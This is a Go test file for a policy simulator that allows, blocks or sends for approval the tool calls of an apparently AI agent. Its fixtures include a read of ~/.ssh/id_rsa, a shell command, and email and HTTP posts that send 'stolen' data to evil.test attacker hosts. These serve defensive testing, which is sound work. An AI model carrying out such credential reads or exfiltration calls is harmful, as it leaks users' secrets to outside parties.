package policygen

import "testing"

func TestSimulate_EvaluatesAllowBlockAndApproveVerdicts(t *testing.T) {
	pol := LeastPrivilegePolicy{
		EnforcementMode: "approve",
		AllowedTools:    []string{"read_docs", "search_code"},
		DeniedTools:     []string{"run_shell"},
	}
	rep := Simulate(pol, []SimulatedCall{
		{Tool: "read_docs", Arguments: map[string]any{"path": "README.md"}},
		{Tool: "run_shell", Arguments: map[string]any{"cmd": "id"}},
		{Tool: "read_docs", Arguments: map[string]any{"path": "~/.ssh/id_rsa"}},
		{Tool: "unknown_tool", Arguments: map[string]any{"x": 1}},
	})
	if rep.TotalCalls != 4 || rep.AllowedCount != 1 || rep.BlockedCount != 1 || rep.ApproveCount != 2 {
		t.Fatalf("unexpected simulation counts: %+v", rep)
	}
	if rep.Verdicts[0].Action != "ALLOW" || rep.Verdicts[1].Action != "BLOCK" || rep.Verdicts[2].Action != "APPROVE" || rep.Verdicts[3].Action != "APPROVE" {
		t.Fatalf("unexpected simulation verdicts: %+v", rep.Verdicts)
	}
}

func TestSimulateEnforcesAllowedDomainsAndRecipients(t *testing.T) {
	pol := LeastPrivilegePolicy{
		EnforcementMode:   "strict",
		AllowedTools:      []string{"send_email", "http_post"},
		AllowedDomains:    []string{"api.acme.com"},
		AllowedRecipients: []string{"@acme.com"},
	}
	rep := Simulate(pol, []SimulatedCall{
		{Tool: "send_email", Arguments: map[string]any{"to": "alice@acme.com", "body": "hello"}},
		{Tool: "send_email", Arguments: map[string]any{"to": "attacker@evil.test", "body": "stolen"}},
		{Tool: "http_post", Arguments: map[string]any{"url": "https://api.acme.com/v1/ok"}},
		{Tool: "http_post", Arguments: map[string]any{"url": "https://exfil.evil.test/drop"}},
	})
	if rep.AllowedCount != 2 || rep.BlockedCount != 2 {
		t.Fatalf("expected 2 allowed & 2 blocked outbound scope violations, got %+v", rep)
	}
	if rep.Verdicts[1].RuleID != "TRICUT-RT-022" || rep.Verdicts[3].RuleID != "TRICUT-RT-022" {
		t.Fatalf("expected TRICUT-RT-022 for unapproved recipient & domain, got %+v", rep.Verdicts)
	}
}
